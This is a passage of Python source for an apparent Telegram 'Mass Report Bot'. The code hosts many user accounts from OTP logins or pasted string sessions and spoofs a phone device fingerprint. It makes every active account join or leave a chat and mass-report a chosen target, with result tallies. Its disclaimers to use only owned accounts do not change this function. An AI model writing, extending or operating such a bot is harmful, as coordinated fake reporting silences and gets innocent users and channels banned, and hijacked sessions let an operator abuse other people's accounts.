        "<h2>👤 𝗔ᴄᴄᴏᴜɴᴛ &amp; 𝗘ᴇɴᴜ</h2>"
        + rows_account
    )

    if priv:
        rich_html += (
            "<h2>⚙️ 𝗕ᴏᴛ 𝗢ᴘᴇʀᴀᴛɪᴏɴᴄ</h2>"
            "<table bordered striped>"
            "<tr><th>Command</th><th>Description</th></tr>"
            "<tr><td><mark><b>/status</b></mark></td><td>View session statistics (active / expired / frozen).</td></tr>"
            "<tr><td><mark><b>/refresh</b></mark></td><td>Verify all sessions — detects expired and frozen accounts.</td></tr>"
            "<tr><td><mark><b>/session</b></mark></td><td>List your saved sessions.</td></tr>"
            "<tr><td><mark><b>/unhost +919876543210</b></mark></td><td>Remove a hosted session.</td></tr>"
            "<tr><td><mark><b>/join &lt;link&gt;</b></mark></td><td>Join a group/channel with all active accounts.</td></tr>"
            "<tr><td><mark><b>/leave &lt;link&gt;</b></mark></td><td>Leave a group/channel with all active accounts.</td></tr>"
            "<tr><td><mark><b>/report &lt;link&gt;</b></mark></td><td>Mass report a target (same as the report button).</td></tr>"
            "<tr><td><mark><b>/checkfreezid</b></mark></td><td>Check frozen sessions — detects recovered accounts.</td></tr>"
            "<tr><td><mark><b>/sudoinfo</b></mark></td><td>View the Owner and Sudo directory.</td></tr>"
            "</table>"
        )

    if owner:
        rich_html += (
            "<h2>👑 𝗢ᴡɴᴇʀ 𝗖ᴏɴᴛʀᴏʟᴄ</h2>"
            "<table bordered striped>"
            "<tr><th>Command</th><th>Description</th></tr>"
            "<tr><td><mark><b>/sudo USER_ID</b></mark></td><td>Grant Sudo access.</td></tr>"
            "<tr><td><mark><b>/removesudo USER_ID</b></mark></td><td>Revoke Sudo access.</td></tr>"
            "<tr><td><mark><b>/removesudoall</b></mark></td><td>Remove all sudo users (main owner only, requires confirm).</td></tr>"
            "<tr><td><mark><b>/addowner USER_ID</b></mark></td><td>Grant full owner-level access.</td></tr>"
            "<tr><td><mark><b>/removeowner USER_ID</b></mark></td><td>Revoke owner access.</td></tr>"
            "<tr><td><mark><b>/removeownerall</b></mark></td><td>Remove all added owners (main owner only, requires confirm).</td></tr>"
            "<tr><td><mark><b>/broadcast</b></mark></td><td>Send an update to all users who started the bot and groups where the bot is present.</td></tr>"
            "<tr><td><mark><b>/addjoinlink &lt;link&gt; [chat_id]</b></mark></td><td>Add a public or private force-join group/channel.</td></tr>"
            "<tr><td><mark><b>/removeaddlink &lt;link&gt;</b></mark></td><td>Disable a force-join link.</td></tr>"
            "<tr><td><mark><b>/joininfo</b></mark></td><td>View configured force-join links and their status.</td></tr>"
            "</table>"
        )

    if priv:
        rich_html += (
            "<h2>🔐 𝗔ᴄᴄᴇᴄ 𝗣ᴇʀᴄᴇɪᴄɪᴏɴ</h2>"
            "<p><b>Owner / Sudo</b> · Authorized bot operations.</p>"
        )
    else:
        rich_html += (
            "<h2>🔐 𝗔ᴄᴄᴇᴄ</h2>"
            "<p>Some operations are restricted to Owner / Sudo.</p>"
        )

    rich_html += (
        "<hr/>"
        "<footer><i>Designed for clear, responsible account management</i> · Only use accounts you own or are authorized to manage.</footer>"
    )

    kb = InlineKeyboardMarkup([[btn("‹  BACK TO MENU  ›", "back")]])
    chat_id = update.effective_chat.id
    api_url = f"https://api.telegram.org/bot{ctx.bot.token}/"

    try:
        if update.callback_query:
            method = "editMessageText"
            payload = {
                "chat_id": chat_id,
                "message_id": update.callback_query.message.message_id,
                "rich_message": {"html": apply_custom_emojis(rich_html)},
                "reply_markup": kb.to_dict(),
            }
        else:
            method = "sendRichMessage"
            payload = {
                "chat_id": chat_id,
                "rich_message": {"html": apply_custom_emojis(rich_html)},
                "reply_markup": kb.to_dict(),
            }

        timeout = aiohttp.ClientTimeout(total=20)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.post(api_url + method, json=payload) as response:
                result = await response.json(content_type=None)
                if not response.ok or not result.get("ok"):
                    raise RuntimeError(
                        result.get("description", f"Telegram API HTTP {response.status}")
                    )

    except Exception as exc:
        logging.warning("Rich help message unavailable; using standard help fallback: %s", exc)
        fallback = (
            "🤖 <b>𝗘𝗔𝗦𝗦 𝗥𝗘𝗣𝗢𝗥𝗧 𝗕𝗢𝗧</b>\n"
            "<i>⭐ COMMAND CENTER · QUICK REFERENCE ⭐</i>\n\n"
            "<b>👤 𝗔ᴄᴄᴏᴜɴᴛ &amp; 𝗘ᴇɴᴜ</b>\n"
            "<b>/start</b> — Open the bot menu\n"
            "<b>/host</b> — Connect your own account (OTP / optional 2FA)\n"
            "<b>/addsession &lt;string&gt;</b> — Add session via string session\n"
            "<b>/stop</b> — Stop your running background operation\n"
            "<b>/cancel</b> — Cancel the current setup\n"
            "<b>/help</b> — Show this guide\n"
        )
        if priv:
            fallback += (
                "\n<b>⚙️ 𝗕ᴏᴛ 𝗢ᴘᴇʀᴀᴛɪᴏɴᴄ</b>\n"
                "<b>/status</b> — View session statistics (active / expired / frozen)\n"
                "<b>/refresh</b> — Verify all sessions (detects frozen accounts too)\n"
                "<b>/session</b> — List saved sessions\n"
                "<b>/unhost +919876543210</b> — Remove a hosted session\n"
                "<b>/join &lt;link&gt;</b> — Join a group/channel with all active accounts\n"
                "<b>/leave &lt;link&gt;</b> — Leave a group/channel with all active accounts\n"
                "<b>/report &lt;link&gt;</b> — Mass report a target\n"
                "<b>/checkfreezid</b> — Check frozen sessions for recovery\n"
                "<b>/sudoinfo</b> — View Owner and Sudo directory\n"
            )
        if owner:
            fallback += (
                "\n<b>👑 𝗢ᴡɴᴇʀ 𝗖ᴏɴᴛʀᴏʟᴄ</b>\n"
                "<b>/sudo USER_ID</b> — Grant Sudo access\n"
                "<b>/removesudo USER_ID</b> — Revoke Sudo access\n"
                "<b>/removesudoall</b> — Remove all sudo users\n"
                "<b>/addowner USER_ID</b> — Grant full owner access\n"
                "<b>/removeowner USER_ID</b> — Revoke owner access\n"
                "<b>/removeownerall</b> — Remove all added owners\n"
                "<b>/addjoinlink &lt;link&gt; [chat_id]</b> — Add a force-join group/channel\n"
                "<b>/removeaddlink &lt;link&gt;</b> — Disable a force-join link\n"
                "<b>/joininfo</b> — View force-join links and status\n"
            )
        fallback += "\n<b>🔐 𝗔ᴄᴄᴇᴄ</b>\nOwner / Sudo: authorized bot operations."
        if update.callback_query:
            await _edit_html_message(ctx, chat_id, update.callback_query.message.message_id, fallback, reply_markup=kb)
        else:
            await _send_html_message(ctx, chat_id, fallback, reply_markup=main_menu_kb())

# ── /host ────────────────────────────────────────────────────────────────
async def host_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Start the native Pyrogram phone → OTP → optional 2FA session flow."""
    if update.effective_chat.type != "private":
        await update.effective_message.reply_text(
            "For account security, /host can only be used in a private chat with this bot."
        )
        return ConversationHandler.END

    await remember_user(update.effective_user)
    uid = update.effective_user.id

    previous = tmp.pop(uid, None)
    if previous:
        await _close_host_client(previous.get("client"))

    if not API_ID or not API_HASH:
        await send_rich_message(
            update, ctx,
            "<h2>❌ PYROGRAM CONFIGURATION MISSING</h2>"
            "<p>Set valid <code>API_ID</code> and <code>API_HASH</code> in hosting Secrets, then restart the bot.</p>",
            main_menu_kb()
        )
        return ConversationHandler.END

    await send_rich_message(
        update, ctx,
        "<h1>📲 PYROGRAM ACCOUNT HOST</h1>"
        "<p>This flow creates a fresh Pyrogram session using the API credentials configured in hosting Secrets.</p>"
        "<hr/><p>Send your phone number in international format:</p>"
        "<p><code>+919876543210</code></p>"
        "<footer>Use only your own Telegram account. Never share your login code or 2FA password with anyone.</footer>",
        cancel_kb()
    )
    uid = update.effective_user.id
    _start_host_timeout(uid, ctx.bot, update.effective_chat.id, "phone number")
    return ADD_PHONE

async def addsession_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Add a session directly via string session. Same flow as /host."""
    await remember_user(update.effective_user)

    if not ctx.args:
        await send_rich_message(
            update, ctx,
            "<h2>🔑 ADD SESSION — STRING SESSION</h2>"
            "<p><i>Add an account using an existing Pyrogram or Telethon string session.</i></p><hr/>"
            "<h3>⌨️ Usage</h3>"
            "<p><code>/addsession YOUR_STRING_SESSION</code></p>"
            "<h3>📋 Notes</h3>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>INFO</th></tr>"
            "<tr><td>Pyrogram string</td><td>Supported ✅</td></tr>"
            "<tr><td>Telethon string</td><td>Supported ✅</td></tr>"
            "<tr><td>Already hosted</td><td>Rejected ❌ (same as /host)</td></tr>"
            "</table>"
            "<footer>⚠️ Only add sessions for accounts you own or are authorized to manage.</footer>",
            main_menu_kb()
        )
        return

    session_string = ctx.args[0].strip()
    uid = update.effective_user.id

    # Sending status
    await send_rich_message(
        update, ctx,
        "<h2>⏳ VALIDATING SESSION…</h2>"
        "<p>Connecting to Telegram to verify the session string.</p>",
    )

    # Try Pyrogram first
    phone = None
    client_type_used = None
    try:
        from pyrogram import Client as PyroClient
        client = PyroClient(
            name="verify_add_session",
            api_id=API_ID,
            api_hash=API_HASH,
            session_string=session_string,
            in_memory=True,
            device_model="Samsung Galaxy S23",
            system_version="Android 13",
            app_version="10.0.1",
            lang_code="en",
            no_updates=True,
        )
        await client.start()
        me = await client.get_me()
        raw_phone = str(me.phone_number or me.id or "")
        phone = ("+" + raw_phone) if raw_phone and not raw_phone.startswith("+") else raw_phone
        await client.stop()
        client_type_used = "pyrogram"
    except Exception as pyro_err:
        logging.info("Pyrogram session validation failed; trying Telethon: %s", pyro_err)
        try:
            from telethon import TelegramClient
            from telethon.sessions import StringSession
            tl_client = TelegramClient(StringSession(session_string), API_ID, API_HASH,
                                       connection_retries=1, retry_delay=1, timeout=15)
            await tl_client.connect()
            if not await tl_client.is_user_authorized():
                await tl_client.disconnect()
                raise Exception("Telethon session not authorized")
            me = await tl_client.get_me()
            raw_phone = str(me.phone or me.id or "")
            phone = ("+" + raw_phone) if raw_phone and not raw_phone.startswith("+") else raw_phone
            await tl_client.disconnect()
            client_type_used = "telethon"
        except Exception as tl_err:
            await send_rich_message(
                update, ctx,
                "<h2>❌ INVALID SESSION</h2>"
                "<p>The provided string session could not be validated.</p>"
                f"<p><code>{html.escape(str(tl_err))}</code></p>"
                "<footer>Make sure the session string is complete and not expired.</footer>",
                main_menu_kb()
            )
            return

    if not phone:
        await send_rich_message(
            update, ctx,
            "<h2>❌ COULD NOT RESOLVE PHONE</h2>"
            "<p>Session is valid but phone number could not be retrieved.</p>",
            main_menu_kb()
        )
        return

    # Check if already hosted (same as /host flow)
    try:
        existing_sessions = await get_all_sessions()
    except Exception:
        logging.exception("Could not check whether session is already hosted")
        await send_rich_message(
            update, ctx,
            "<h2>❌ DATABASE CHECK FAILED</h2>"
            "<p>Could not verify whether this account is already hosted.</p>",
            main_menu_kb()
        )
        return

    for item in existing_sessions:
        stored = str(item.get("phone", "")).strip()
        if stored == phone or stored == phone.lstrip("+") or "+" + stored == phone:
            await send_rich_message(
                update, ctx,
                "<h2>⚠️ ACCOUNT ALREADY HOSTED</h2>"
                f"<p><code>{html.escape(phone)}</code> is already hosted in this bot.</p>"
                "<footer>No changes were made. The existing session was left unchanged.</footer>",
                main_menu_kb()
            )
            return

    # Save to database
    try:
        await save_session(uid, phone, session_string, client_type=client_type_used)
        await send_rich_message(
            update, ctx,
            "<h1>✅ SESSION ADDED</h1>"
            f"<p><code>{html.escape(phone)}</code> has been connected successfully.</p>"
            "<p><i>This session was added via string session — same as a hosted account.</i></p>"
            "<footer>Your session is now active and saved in the database.</footer>",
            main_menu_kb()
        )
    except Exception as e:
        await send_rich_message(
            update, ctx,
            f"<h2>❌ SESSION SAVE ERROR</h2><p><code>{html.escape(str(e))}</code></p>",
            main_menu_kb()
        )


# ── /stop ────────────────────────────────────────────────────────────────
async def stop_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    user_tasks = _get_user_tasks(uid)
    if not user_tasks:
        await send_rich_message(
            update, ctx,
            "<h2>🚫 NO ACTIVE OPERATION</h2>"
            "<p>You have no running background operation to stop.</p>"
            "<footer>Use the 🚫 Stop Progress button on the live progress message to cancel an operation.</footer>",
            main_menu_kb()
        )
        return
    # Cancel all user tasks
    cancelled = 0
    for msg_id, task in user_tasks:
        event = _get_cancel_event(uid, msg_id)
        if event:
            event.set()
        if not task.done():
            task.cancel()
        cancelled += 1
    await send_rich_message(
        update, ctx,
        f"<h2>🚫 STOP SIGNAL SENT</h2>"
        f"<p>Cancellation requested for <b>{cancelled}</b> active operation(s).</p>"
        "<footer>The operation(s) will stop after the current step finishes.</footer>",
        main_menu_kb()
    )


# ── /status ────────────────────────────────────────────────────────────────
def rich_text_with_custom_emojis(value: str):
    return _shared_rich_text_with_custom_emojis(value)


def build_status_summary_blocks(counts: dict):
    rows = [
        ("🟢 Active",  counts["active"],  "success", "status_view:active"),
        ("🔴 Expired", counts["expired"], "danger",  "status_view:expired"),
        ("🧊 Frozen",  counts.get("frozen", 0), "primary", "status_view:frozen"),
        ("📦 Total",   counts["total"],  "primary", "status_view:total"),
    ]
    cells = [[
        {"text": "STATUS", "is_header": True},
        {"text": "COUNT", "is_header": True, "align": "center"},
        {"text": "DETAILS", "is_header": True, "align": "center"},
    ]]
    for label, count, style, callback in rows:
        cells.append([
            {"text": rich_text_with_custom_emojis(label)},
            {"text": str(count), "align": "center"},
            {"text": [{"type": "button", "button": {
                "text": "ᴠɪᴇᴡ", "style": style, "callback_data": callback
            }}], "align": "center"},
        ])
    return [
        {"type": "heading", "size": 1, "text": rich_text_with_custom_emojis("📊 ACCOUNT STATUS")},
        {"type": "paragraph", "text": "Live session overview"},
        {"type": "divider"},
        {"type": "table", "cells": cells, "is_bordered": True, "is_striped": True},
        {"type": "footer", "text": "Session statistics"},
    ]


async def edit_status_summary(ctx, chat_id: int, message_id: int, counts: dict):
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "rich_message": {"blocks": convert_rich_blocks(build_status_summary_blocks(counts))},
        "reply_markup": status_kb().to_dict(),
    }
    timeout = aiohttp.ClientTimeout(total=15)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        async with session.post(api_base + "editMessageText", json=payload) as response:
            data = await response.json(content_type=None)
            if not response.ok or not data.get("ok"):
                raise RuntimeError(data.get("description", "Status summary edit failed"))


async def status_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await require_access(update, ctx):
        return
    records = await get_all_status_sessions()
    counts = {
        "active":  sum(1 for item in records if item.get("active", False) and not item.get("frozen", False)),
        "expired": sum(1 for item in records if not item.get("active", False) and not item.get("frozen", False)),
        "frozen":  sum(1 for item in records if item.get("frozen", False)),
        "total":   len(records),
    }
    cached = {
        "owner_id": update.effective_user.id,
        "counts": counts,
        "active":  [item.get("phone", "Unknown") for item in records if item.get("active", False) and not item.get("frozen", False)],
        "expired": [item.get("phone", "Unknown") for item in records if not item.get("active", False) and not item.get("frozen", False)],
        "frozen":  [item.get("phone", "Unknown") for item in records if item.get("frozen", False)],
        "total":   [item.get("phone", "Unknown") for item in records],
    }
    rich_fallback = (
        "<h1>📊 ACCOUNT STATUS</h1><p><i>Live session overview</i></p><hr/>"
        "<table bordered striped><tr><th>STATUS</th><th>COUNT</th><th>DETAILS</th></tr>"
        f"<tr><td>🟢 Active</td><td><b>{counts['active']}</b></td><td>ᴠɪᴇᴡ</td></tr>"
        f"<tr><td>🔴 Expired</td><td><b>{counts['expired']}</b></td><td>ᴠɪᴇᴡ</td></tr>"
        f"<tr><td>🧊 Frozen</td><td><b>{counts['frozen']}</b></td><td>ᴠɪᴇᴡ</td></tr>"
        f"<tr><td>📦 Total</td><td><b>{counts['total']}</b></td><td>ᴠɪᴇᴡ</td></tr></table>"
        "<footer>Session statistics</footer>"
    )
    if update.callback_query and update.callback_query.message:
        message_id = update.callback_query.message.message_id
        chat_id = update.callback_query.message.chat_id
        ctx.application.bot_data[f"status:{chat_id}:{message_id}"] = cached
        try:
            await edit_status_summary(ctx, chat_id, message_id, counts)
            return
        except Exception as exc:
            logging.debug("Rich status summary edit unavailable; using fallback: %s", exc)
            await _edit_html_message(ctx, chat_id, message_id, rich_fallback, reply_markup=status_view_kb())
            return

    chat_id = update.effective_chat.id
    fallback_text = (
        "📊 <b>ACCOUNT STATUS</b>\n\n"
        f"🟢 Active: <code>{counts['active']}</code>\n"
        f"🔴 Expired: <code>{counts['expired']}</code>\n"
        f"📦 Total: <code>{counts['total']}</code>"
    )
    message_id = await _rich_send_blocks_new(
        ctx, chat_id, build_status_summary_blocks(counts),
        rich_fallback, status_kb(), fallback_text,
        fallback_markup=status_view_kb()
    )
    if message_id is not None:
        ctx.application.bot_data[f"status:{chat_id}:{message_id}"] = cached


def build_refresh_summary_blocks(result: dict):
    rows = [
        ("🟢 ACTIVE",   result["active"],   "success", "refresh_view:active"),
        ("🔴 EXPIRED",  result["expired"],  "danger",  "refresh_view:expired"),
        ("🧊 FROZEN",   result.get("frozen", 0), "primary", "refresh_view:frozen"),
        ("⚡ UNFROZEN", result.get("newly_unfrozen", 0), "success", "refresh_view:newly_unfrozen"),
        ("⚠️ ERRORS",  result["errors"],   "danger",  "refresh_view:errors"),
        ("🎁 CHECKED",  result["checked"],  "primary", "refresh_view:checked"),
    ]
    cells = [[
        {"text": "STATUS", "is_header": True},
        {"text": "COUNT", "is_header": True, "align": "center"},
        {"text": "DETAILS", "is_header": True, "align": "center"},
    ]]
    for label, count, style, callback in rows:
        cells.append([
            {"text": rich_text_with_custom_emojis(label)},
            {"text": str(count), "align": "center"},
            {"text": [{"type": "button", "button": {
                "text": "ᴠɪᴇᴡ", "style": style, "callback_data": callback
            }}], "align": "center"},
        ])
    return [
        {"type": "heading", "size": 1, "text": rich_text_with_custom_emojis("⭐ SESSION REFRESH COMPLETE")},
        {"type": "paragraph", "text": "All available session checks have finished."},
        {"type": "divider"},
        {"type": "table", "cells": cells, "is_bordered": True, "is_striped": True},
        {"type": "footer", "text": rich_text_with_custom_emojis("🔐 Account numbers were kept private during verification")},
    ]


async def edit_refresh_summary(ctx, chat_id: int, message_id: int, result: dict):
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "rich_message": {"blocks": convert_rich_blocks(build_refresh_summary_blocks(result))},
        "reply_markup": status_kb().to_dict(),
    }
    timeout = aiohttp.ClientTimeout(total=15)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        async with session.post(api_base + "editMessageText", json=payload) as response:
            data = await response.json(content_type=None)
            if not response.ok or not data.get("ok"):
                raise RuntimeError(data.get("description", "Rich summary edit failed"))


def _build_info_cells(info: dict, target: str, callback: str) -> list:
    """Build target info rows with a Status-style VIEW button in every DETAILS cell."""
    _TYPE_LABELS = {
        "public_group":   "🌐 Public Group",
        "private_group":  "🔒 Private Group",
        "public_channel": "📢 Public Channel",
        "private_channel":"🔐 Private Channel",
        "user":           "👤 User Account",
        "bot":            "🤖 Bot",
        "unknown":        "❔ Unknown",
    }
    _U = "Unknown"
    name     = str(info.get("name") or target or _U)
    eid      = str(info.get("id") or _U)
    typ      = _TYPE_LABELS.get(info.get("type") or "unknown", "❔ Unknown")
    uname    = ("@" + info["username"]) if info.get("username") else _U
    link     = info.get("link") or _U
    id_link  = info.get("id_link") or _U
    ekind    = info.get("entity_kind", "unknown")

    def view_cell():
        return {"text": [{"type": "button", "button": {
            "text": "ᴠɪᴇᴡ", "style": "primary", "callback_data": callback,
        }}], "align": "center"}

    cells = [[
        {"text": "FIELD", "is_header": True},
        {"text": "VALUE", "is_header": True},
        {"text": "DETAILS", "is_header": True, "align": "center"},
    ]]
    cells.extend([
        [{"text": "📌 Name"},     {"text": [{"type": "bold",   "text": name}]}, view_cell()],
        [{"text": "🆔 ID"},       {"text": [{"type": "code",   "text": eid}]}, view_cell()],
        [{"text": "🏷️ Type"},    {"text": typ}, view_cell()],
        [{"text": "👤 Username"}, {"text": [{"type": "code",   "text": uname}] if uname != _U else [{"type": "italic", "text": _U}]}, view_cell()],
        [{"text": "🔗 Link"},     {"text": [{"type": "url", "url": link, "text": link}] if link != _U else [{"type": "italic", "text": _U}]}, view_cell()],
    ])
    if ekind in ("user", "bot"):
        cells.append([
            {"text": "📲 ID Link"},
            {"text": [{"type": "url", "url": id_link, "text": id_link}] if id_link != _U else [{"type": "italic", "text": _U}]},
            view_cell(),
        ])
    return cells


def build_join_summary_blocks(join_result: dict, total: int, target: str, target_info: dict = None) -> list:
    rows = [
        ("✅ Joined",        join_result["joined"],  "success", "join_view:joined"),
        ("🔄 Already Member",join_result["already"], "primary", "join_view:already"),
        ("📨 Request Sent",  join_result["request_sent"], "primary", "join_view:request_sent"),
        ("❌ Failed",        join_result["failed"],  "danger",  "join_view:failed"),
        ("👥 Total Accounts",total,                  "primary", "join_view:total"),
    ]
    cells = [[
        {"text": "RESULT", "is_header": True},
        {"text": "COUNT", "is_header": True, "align": "center"},
        {"text": "DETAILS", "is_header": True, "align": "center"},
    ]]
    for label, count, style, cb_data in rows:
        cells.append([
            {"text": label},
            {"text": [{"type": "bold", "text": str(count)}], "align": "center"},
            {"text": [{"type": "button", "button": {
                "text": "ᴠɪᴇᴡ", "style": style, "callback_data": cb_data,
            }}], "align": "center"},
        ])
    info        = target_info or {}
    entity_name = str(info.get("name") or target)
    info_cells  = _build_info_cells(info, target, "join_view:target_info")
    return [
        {"type": "heading", "size": 1, "text": "✅ JOIN COMPLETE"},
        {"type": "paragraph", "text": f"All accounts processed for {entity_name}"},
        {"type": "divider"},
        {"type": "heading", "size": 2, "text": "🎯 Target Info"},
        {"type": "table", "cells": info_cells, "is_bordered": True, "is_striped": True},
        {"type": "heading", "size": 2, "text": "📊 Results"},
        {"type": "table", "cells": cells, "is_bordered": True, "is_striped": True},
        {"type": "footer", "text": "Join operation finished."},
    ]


async def edit_join_summary(ctx, chat_id: int, message_id: int,
                            join_result: dict, total: int, target: str, target_info: dict = None):
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "rich_message": {"blocks": convert_rich_blocks(build_join_summary_blocks(join_result, total, target, target_info))},
        "reply_markup": main_menu_kb().to_dict(),
    }
    timeout = aiohttp.ClientTimeout(total=15)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        async with session.post(api_base + "editMessageText", json=payload) as response:
            data = await response.json(content_type=None)
            if not response.ok or not data.get("ok"):
                raise RuntimeError(data.get("description", "Join summary edit failed"))


def build_report_summary_blocks(result: dict, target: str, total_ids: int, count: int,
                                target_info: dict = None) -> list:
    rows = [
        ("✅ Success",        result["success"],    "success", "report_view:success"),
        ("❌ Failed",         result["failed"],     "danger",  "report_view:failed"),
        ("🔴 Expired",       result["expired"],    "danger",  "report_view:expired"),
        ("👥 Total IDs",     total_ids,            "primary", "report_view:total"),
        ("📊 Total Reports", total_ids * count,    None,      None),
    ]
    cells = [[
        {"text": "RESULT",  "is_header": True},
        {"text": "COUNT",   "is_header": True, "align": "center"},
        {"text": "DETAILS", "is_header": True, "align": "center"},
    ]]
    for label, count_val, style, cb_data in rows:
        if cb_data:
            detail_cell = {"text": [{"type": "button", "button": {
                "text": "ᴠɪᴇᴡ", "style": style, "callback_data": cb_data,
            }}], "align": "center"}
        else:
            detail_cell = {"text": "—", "align": "center"}
        cells.append([
            {"text": label},
            {"text": [{"type": "bold", "text": str(count_val)}], "align": "center"},
            detail_cell,
        ])

    info        = target_info or {}
    entity_name = str(info.get("name") or target)
    info_cells  = _build_info_cells(info, target, "report_view:target_info")

    blocks = [
        {"type": "heading",  "size": 1, "text": "📊 REPORT COMPLETE"},
        {"type": "paragraph","text": f"Mass report finished · Target: {entity_name}"},
        {"type": "divider"},
        {"type": "heading", "size": 2, "text": "🎯 Target Info"},
        {"type": "table", "cells": info_cells, "is_bordered": True, "is_striped": True},
        {"type": "heading", "size": 2, "text": "📊 Results"},
        {"type": "table", "cells": cells, "is_bordered": True, "is_striped": True},
    ]
    if result.get("errors"):
        unique = list(set(result["errors"]))[:5]
        err_items = [{"type": "paragraph", "text": e} for e in unique]
        blocks += [{"type": "heading", "size": 3, "text": "⚠️ ERRORS"}] + err_items
    blocks.append({"type": "footer", "text": "Report session complete."})
    return blocks


async def edit_report_summary(ctx, chat_id: int, message_id: int,
                              result: dict, target: str, total_ids: int, count: int,
                              target_info: dict = None):
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "rich_message": {"blocks": convert_rich_blocks(
            build_report_summary_blocks(result, target, total_ids, count, target_info)
        )},
        "reply_markup": main_menu_kb().to_dict(),
    }
    timeout = aiohttp.ClientTimeout(total=15)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        async with session.post(api_base + "editMessageText", json=payload) as response:
            data = await response.json(content_type=None)
            if not response.ok or not data.get("ok"):
                raise RuntimeError(data.get("description", "Report summary edit failed"))


def build_leave_summary_blocks(leave_result: dict, total: int, target: str, target_info: dict = None) -> list:
    rows = [
        ("🟢 Leaved",        leave_result["leaved"],    "success", "leave_view:leaved"),
        ("🟡 No Member",     leave_result["no_member"], "primary", "leave_view:no_member"),
        ("🔴 Failed",        leave_result["failed"],    "danger",  "leave_view:failed"),
        ("📦 Total Accounts",total,                     "primary", "leave_view:total"),
    ]
    cells = [[
        {"text": "RESULT", "is_header": True},
        {"text": "COUNT", "is_header": True, "align": "center"},
        {"text": "DETAILS", "is_header": True, "align": "center"},
    ]]
    for label, count, style, cb_data in rows:
        cells.append([
            {"text": label},
            {"text": [{"type": "bold", "text": str(count)}], "align": "center"},
            {"text": [{"type": "button", "button": {
                "text": "ᴠɪᴇᴡ", "style": style, "callback_data": cb_data,
            }}], "align": "center"},
        ])
    info        = target_info or {}
    entity_name = str(info.get("name") or target)
    info_cells  = _build_info_cells(info, target, "leave_view:target_info")
    return [
        {"type": "heading",  "size": 1, "text": "🚪 LEAVE COMPLETE"},
        {"type": "paragraph","text": f"All accounts processed for {entity_name}"},
        {"type": "divider"},
        {"type": "heading", "size": 2, "text": "🎯 Target Info"},
        {"type": "table", "cells": info_cells, "is_bordered": True, "is_striped": True},
        {"type": "heading", "size": 2, "text": "📊 Results"},
        {"type": "table", "cells": cells, "is_bordered": True, "is_striped": True},
        {"type": "footer", "text": "Leave operation finished."},
    ]


async def edit_leave_summary(ctx, chat_id: int, message_id: int,
                             leave_result: dict, total: int, target: str, target_info: dict = None):
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "rich_message": {"blocks": convert_rich_blocks(build_leave_summary_blocks(leave_result, total, target, target_info))},
        "reply_markup": main_menu_kb().to_dict(),
    }
    timeout = aiohttp.ClientTimeout(total=15)
    async with aiohttp.ClientSession(timeout=timeout) as session:
        async with session.post(api_base + "editMessageText", json=payload) as response:
            data = await response.json(content_type=None)
            if not response.ok or not data.get("ok"):
                raise RuntimeError(data.get("description", "Leave summary edit failed"))


# ── Background task: Refresh ────────────────────────────────────────────────
async def _run_refresh_task(
    ctx: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    uid: int,
    msg_id: int,
    cancel_event: asyncio.Event,
):
    api_base = f"https://api.telegram.org/bot{ctx.bot.token}/"
    progress_lines = []

    def build_progress_html(index: int, total: int, latest: list, finished: bool = False):
        percent = int((index / total) * 100) if total else 100
        title = "⭐ SESSION REFRESH COMPLETE" if finished else "⭐ SESSION REFRESH"
        state = "All session checks finished" if finished else "Verifying connected sessions"
        rows = "".join(
            f"<tr><td>{icon}</td><td><code>{phone}</code></td><td><b>{label}</b></td></tr>"
            for icon, phone, label in latest
        )
        if not rows:
            rows = '<tr><td>🔄</td><td colspan="2">Preparing checks…</td></tr>'
        return (
            f"<h1>{title}</h1>"
            f"<p><i>{state}</i></p><hr/>"
            f"<h2>📊 Progress · {index}/{total}</h2>"
            f"<p><b>{percent}%</b> completed</p>"
            "<table bordered striped>"
            "<tr><th>STATUS</th><th>ACCOUNT</th><th>RESULT</th></tr>"
            f"{rows}"
            "</table>"
            "<footer>🔐 Account numbers are masked for privacy</footer>"
        )

    async def publish_progress(html_content: str, with_stop_btn: bool = True):
        rich_html = apply_custom_emojis(html_content)
        payload = {
            "chat_id": chat_id,
            "message_id": msg_id,
            "rich_message": {"html": rich_html},
        }
        # Show stop button only while running
        if with_stop_btn:
            payload["reply_markup"] = stop_progress_kb(uid, msg_id).to_dict()
        try:
            timeout = aiohttp.ClientTimeout(total=15)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                async with session.post(api_base + "editMessageText", json=payload) as response:
                    result = await response.json(content_type=None)
                    if not response.ok or not result.get("ok"):
                        raise RuntimeError(result.get("description", "Refresh progress update failed"))
        except Exception as exc:
            logging.warning("Refresh progress update failed: %s", exc)

    async def report_progress(index: int, total: int, phone: str, status: str):
        # Check cancellation
        if cancel_event.is_set():
            raise asyncio.CancelledError("User requested stop")
        icon, label = {
            "active":          ("🟢", "ACTIVE"),
            "expired":         ("🔴", "EXPIRED"),
            "frozen":          ("🧊", "FROZEN"),
            "error":           ("⚠️", "CHECK ERROR"),
        }.get(status, ("ℹ️", status.upper()))
        phone_text = str(phone or "Unknown")
        masked_phone = ("••••" + phone_text[-4:]) if len(phone_text) > 4 else phone_text
        progress_lines.append((icon, html.escape(masked_phone), label))
        visible_lines = progress_lines[-6:]
        panel = build_progress_html(index, total, visible_lines)
        await publish_progress(panel, with_stop_btn=True)

    stopped = False
    try:
        result = await refresh_all_sessions(on_progress=report_progress)
    except asyncio.CancelledError:
        stopped = True
        result = {"active": 0, "expired": 0, "errors": 0, "checked": 0,
